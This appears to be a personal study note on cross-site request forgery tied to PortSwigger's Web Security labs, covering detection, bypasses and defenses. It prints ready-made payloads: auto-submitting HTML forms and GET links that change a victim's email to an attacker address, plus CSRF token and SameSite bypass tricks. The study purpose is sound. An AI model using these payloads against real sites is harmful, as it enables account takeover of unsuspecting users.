# 🎭 Cross-Site Request Forgery (CSRF)
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** A state-changing action relies only on the session cookie, with no unpredictable token — so another site can trigger it in the victim's browser.
>
> **FLOW:** FIND STATE-CHANGE REQUEST → CHECK TOKEN DEFENSES → BYPASS/REMOVE → HOST AUTO-SUBMIT PAGE → VICTIM FIRES IT
>
> **PRIMARY CHECKS:** does the action need a CSRF token? is it validated? SameSite cookie?
>
> **GOAL:** Force the victim to perform an action (change email/password) → account takeover.

---

## 🎯 OBJECTIVE

CSRF makes a logged-in victim's browser send a forged request the attacker chose, using the victim's cookies automatically. It requires three things: a **relevant action**, **cookie-based session handling**, and **no unpredictable parameter** the attacker can't guess. Break any defense around the token and you can usually change the victim's email → reset password → own the account.

---

# 🔎 01 — DETECTION

> [!CHECK]
> For a state-changing request (change email, transfer, etc.):
> - [ ] Is there a CSRF token? Is it actually **validated** server-side?
> - [ ] Is the token tied to the **session**, or interchangeable between users?
> - [ ] What's the cookie `SameSite` attribute (`None`/`Lax`/`Strict`)?
> - [ ] Does it accept the request as `GET`, or without `Content-Type` scrutiny?

---

# 💥 02 — EXPLOITATION

## Baseline PoC (no/ignored token)
```html
<form action="https://target/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

## Token-defense bypasses
```text
- Token validated only when present → DELETE the token param entirely
- Token not tied to session → use your own valid token in the victim's request
- Token tied to a non-session cookie → set it via a cookie-injection/XSS side channel
- Token in a predictable/duplicated place → reuse
- Method change: if POST needs a token but GET doesn't → use GET
```

## SameSite bypasses
```text
- SameSite=Lax (default): top-level GET navigations still send the cookie → use a GET-based CSRF or window.open
- Sibling subdomain / on-site gadget (open redirect, XSS) issues the request same-site
- SameSite=None → classic cross-site CSRF works directly
```

## For JSON endpoints
```text
- If it accepts text/plain or form-encoded, submit via a form (no preflight)
- Flash/legacy or CORS misconfig may allow the cross-site POST
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> Visiting your hosted page while logged into the target performs the action (email changed to yours). Confirm with a **victim** session, not your own — PortSwigger's "Deliver to victim" closes the loop.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| **CSRF tokens** | Unpredictable, per-session, validated on every state change |
| `SameSite=Strict`/`Lax` cookies | Browser withholds cookie on cross-site requests |
| Re-auth / verify current password | For sensitive changes (email/password) |
| Check `Origin`/`Referer` | Defence in depth (not alone) |

---

# ⚡ 05 — QUICK REFERENCE

| Situation | Attack |
|---|---|
| No token | auto-submit `<form>` PoC |
| Token checked only if present | drop the token param |
| Token not session-bound | use your own token |
| GET works | `<img>`/link GET CSRF |
| SameSite=Lax | top-level GET navigation |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **CSRF dies if any unpredictable, session-bound value is required — so your job is to prove the token isn't that.** Test: remove it, swap another user's, change the method. Modern `SameSite=Lax` defaults block naive cross-site POSTs, so pivot to GET-based or same-site gadgets (open redirect/XSS). The payoff is a forced email/password change → takeover.

---

# 🧰 OPERATOR ARSENAL

### Auto-submit PoC (host and deliver)
```html
<html><body onload="document.forms[0].submit()">
<form action="https://target/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form></body></html>
```
### JSON endpoint via form (no preflight if text/plain accepted)
```html
<form action="https://target/api/email" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","x":"' value='"}'>
</form>
```
### GET-based (SameSite=Lax top-level nav)
```html
<a href="https://target/email/change?email=attacker@evil.com">Click</a>
<script>location='https://target/email/change?email=attacker@evil.com'</script>
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Token present? validated? session-bound? (try remove / swap / reuse)
> - [ ] Method swap (POST→GET) bypass
> - [ ] SameSite value → Lax→GET nav, None→direct, Strict→same-site gadget
> - [ ] JSON endpoint reachable via form (text/plain)?
> - [ ] Confirmed in a VICTIM session (change email/password)

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
